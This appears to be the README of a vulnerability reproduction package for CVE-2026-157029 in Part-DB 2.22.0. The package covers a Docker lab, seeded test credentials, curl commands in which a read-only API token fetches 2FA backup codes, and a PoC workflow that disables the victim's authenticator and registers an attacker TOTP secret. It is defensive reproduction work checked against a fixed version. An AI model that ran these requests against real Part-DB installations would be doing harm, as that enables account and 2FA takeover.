# Part-DB 2.22.0 —— 复现镜像 + CVE-2026-157029 复现交付

本目录是交付根目录：一个 Part-DB **2.22.0** 通用复现镜像（`role=repro`），以及 CVE-2026-157029
（READ_ONLY 个人 API token 满足 `IS_AUTHENTICATED_FULLY` → 可读 2FA 备份码、关闭 Google Authenticator、
注册攻击者 TOTP 密钥接管 2FA）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、`tar_sha256`/`tar_bytes`、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-157029.md`
- PoC：`poc/cve-2026-157029.py`；证据：`evidence/CVE-2026-157029.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-157029-nvd-candidates.md`（命中 16、候选 15、已选 0，未扩张）

## 镜像

- 交付镜像 tag：`part-db:2.22.0`；digest：`sha256:9d3d94aa183598f57696461d4d1f067bc1a5cbb2cf56b6f714692876c4db5108`
- 交付 tar：项目根 `part-db_2.22.0.tar`
  （`tar_sha256=0b219f39edd24a261bbf58a1925d3bafbc9bcb44b1513167df6511c38c568e15`，`tar_bytes=1183235584`）
- 构建：以上游官方镜像 `docker.1ms.run/jbtronics/part-db1:2.22.0`（PHP 8.4 + apache2 + php-fpm）为基础，
  在一个容器里并排放两个 Part-DB 站点（各自独立 SQLite 数据库）：
  - 容器 `:80`   `/var/www/html` ↔ **Part-DB 2.22.0**（官方镜像树，未改动）→ 受影响目标
  - 容器 `:8082` `/var/www/html-fixed` ↔ **Part-DB 2.22.2**（官方 release `partdb_with_assets.zip`，含
    修复补丁 `BrowserLoginVoter` / `IS_AUTHENTICATED_FULLY_IN_BROWSER`，`VERSION=2.22.2`）→ 修复版对照
  - 第二个 Apache vhost（`/etc/apache2/sites-available/partdb-fixed.conf` + `Listen 8082`），与 80 端口共用
    同一个 php-fpm socket；两站点各自 `var/db/app.db`（烘进镜像，非 VOLUME 路径）。
- 构建文件与源码分析材料已归档到兄弟目录 `part-db_2.22.0_build/`（不在交付目录内）。
- 镜像本身不含私有前缀；镜像命名空间前缀由构建者本机决定（见下面自发现命令）。

## 导入镜像

```bash
docker load -i part-db_2.22.0.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^part-db:2\.22\.0$' | head -1)
echo "$IMG"          # part-db:2.22.0
sha256sum part-db_2.22.0.tar   # 与 MANIFEST.json 的 image.tar_sha256 / tar_bytes 对照
```

## 启动

```bash
# 两个宿主端口必须相邻：vuln = P，fixed control = P+1（PoC 默认把对照端口设为 target 端口 +1）
docker run -d --name partdb_157029 \
  -p 127.0.0.1:18160:80 \
  -p 127.0.0.1:18161:8082 \
  part-db:2.22.0
for i in $(seq 1 30); do
  [ "$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' --max-time 3 http://127.0.0.1:18160/en/login)" = 200 ] && break
  sleep 1
done
docker port partdb_157029    # 80/tcp -> 127.0.0.1:18160, 8082/tcp -> 127.0.0.1:18161
```

- 容器内 `:80` = **Part-DB 2.22.0**（受影响）；`:8082` = **Part-DB 2.22.2**（修复版对照）。
- 两个站点在镜像构建时已执行 `doctrine:migrations:migrate`（`INITIAL_ADMIN_PW=LabAdmin157029!`）并写入相同种子：
  - 用户 `victim`（组 `users`）/ 口令 `VictimPass157029!`
  - `victim` 已启用 Google Authenticator 2FA（seed secret `JBSWY3DPEHPK3PXP`）+ 15 个备份码
    （`4f2a9c1b 7e3d6a0f b18c5e92 d47f0a63 9c2e71b5 e6a8d34c 1b7f9e20 c3d5a846 5a9e2c71 8f4b6d13 2d7c0e9a
    a6e1f58b f09d3c47 3b8a5f26 6c1e94d0`）
  - `victim` 的 **READ_ONLY 个人 API token**（`api_tokens.level=1`，名称 `victim-readonly-token-157029`）：
    `tcp_3d0f6a2c9b1e4d7f8a5c2e9b6d3f0a7c4e1b8d5f2a9c6e3b0d7f4a1c8e5b2d9f`
  - 管理员 `admin` / `LabAdmin157029!`（migration 默认创建；PoC 不用）
- 配置：`APP_ENV=docker`、`DATABASE_URL=sqlite:///%kernel.project_dir%/var/db/app.db`、`DEMO_MODE=0`、
  `OAUTH_SERVER_ENABLED=0`（上游默认值）。
- **安全提示**：上述口令与 API token 是实验用弱凭据，镜像只用于本地复现；不要发布到公网或不可信网络。

## 一键验证

```bash
TOKEN=tcp_3d0f6a2c9b1e4d7f8a5c2e9b6d3f0a7c4e1b8d5f2a9c6e3b0d7f4a1c8e5b2d9f
curl -s --noproxy '*' -o /dev/null -w '2.22.0 anon GET backup_codes -> %{http_code}\n' http://127.0.0.1:18160/en/user/2fa_backup_codes            # 302（跳登录）
curl -s --noproxy '*' -o /dev/null -w '2.22.0 token GET backup_codes -> %{http_code}\n' -H "Authorization: Bearer $TOKEN" http://127.0.0.1:18160/en/user/2fa_backup_codes   # 200（漏洞）
curl -s --noproxy '*' -o /dev/null -w '2.22.2 token GET backup_codes -> %{http_code}\n' -H "Authorization: Bearer $TOKEN" http://127.0.0.1:18161/en/user/2fa_backup_codes   # 403（已修复）
```

跑 PoC（**非幂等**：会关闭 victim 的 Google 2FA 并用攻击者密钥重开；重跑前请重启容器回到干净种子状态）：

```bash
REPRO_NONCE=manual-nonce-157029 python3 poc/cve-2026-157029.py --target http://127.0.0.1:18160
# 末行应为：REPRO_VERDICT: PASS ...
```

一体化抓包 + nonce 绑定 + 校验（需要 dumpcap/tshark，见插件 preflight）：

```bash
docker rm -f partdb_157029 >/dev/null 2>&1
docker run -d --name partdb_157029 -p 127.0.0.1:18160:80 -p 127.0.0.1:18161:8082 part-db:2.22.0
for i in $(seq 1 30); do [ "$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' --max-time 3 http://127.0.0.1:18160/en/login)" = 200 ] && break; sleep 1; done

bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-157029.py \
  --project "$PWD" --target http://127.0.0.1:18160 --cve CVE-2026-157029 \
  --capture-filter "tcp port 18160 or tcp port 18161" --iface lo \
  --update-manifest --force
# 末行：REPRO_VERIFY: PASS
```

- PoC 开头 `sleep(1.0)`、结尾 `sleep(1.5)` 用于等 `dumpcap` 附着并让 pcapng 缓冲落盘；所有请求都带
  `X-Repro-Nonce: <REPRO_NONCE>`。抓包过滤同时覆盖 18160（2.22.0）与 18161（2.22.2），
  因此同一份 PCAP 里既有触发流量也有修复版对照流量。

## 已知现象

- 启动约 3–8 秒即可用（php-fpm + apache2 启动）；入口 `http://127.0.0.1:18160/en/login` 返回 200 即就绪。
- 站点有 locale 前缀：路径为 `/en/user/settings`、`/en/user/2fa_backup_codes`、`/en/login`、`/en/2fa`、
  `/en/2fa_check`。
- Part-DB 表单 CSRF 是 Symfony 7.4 无状态 double-submit：页面里 `_token` 的初始值是占位符 `csrf-token`，
  浏览器端 JS 生成随机 token 并写入同名 Cookie；服务端也接受 `csrf-token: <token>` 请求头。PoC 用
  「表单字段 `...[_token]` + 请求头 `csrf-token` 同值」模拟浏览器提交，属正常表单流程。
- 受影响的只是 2.22.0 实例；2.22.2 实例对同一 token 的 `/user/2fa_backup_codes`、`/user/settings`
  （GET/POST）均返回 403。
- PoC 不是幂等的（会改 victim 的 2FA 状态）；重启容器即可恢复到镜像内烘好的种子状态。
- 扩展检索（`docs/CVE-2026-157029-nvd-candidates.md`）：NVD API 通道命中 16 条，候选 15 条全部 skipped
  （`no-cpe` / `av-not-network` / `version-mismatch`），`selected=0`，未扩张复现。

## 交付文件清单

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（schema=1）：镜像 digest、tar 校验和、CVE 条目、nonce、PCAP 绑定 |
| `REPORT-CVE-2026-157029.md` | 复现报告（结论 PASS、前置条件、环境、步骤、PCAP 逐请求摘要、边界） |
| `poc/cve-2026-157029.py` | PoC（自包含，末行 `REPRO_VERDICT`） |
| `evidence/CVE-2026-157029.pcap` | 298 帧真实抓包（lo，filter `tcp port 18160 or tcp port 18161`） |
| `evidence/SHA256SUMS` / `evidence/MAP.tsv` | PCAP 校验和与抓包溯源 |
| `docs/CVE-2026-157029-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索结果 |
| `part-db_2.22.0.tar` | 镜像交付 tar（`docker load -i` 导入） |

## STATUS

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-157029 | PASS | 298 | evidence/CVE-2026-157029.pcap | poc/cve-2026-157029.py | REPORT-CVE-2026-157029.md | Part-DB 2.22.0: victim READ_ONLY API token read 15/15 backup codes (GET /en/user/2fa_backup_codes HTTP 200), disabled victim Google Authenticator via POST /en/user/settings (302), re-registered attacker TOTP secret KRSXG5CTMVRXEZLU and then logged in as victim with victim password + attacker TOTP code; fixed 2.22.2 returns 403 for the same token |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
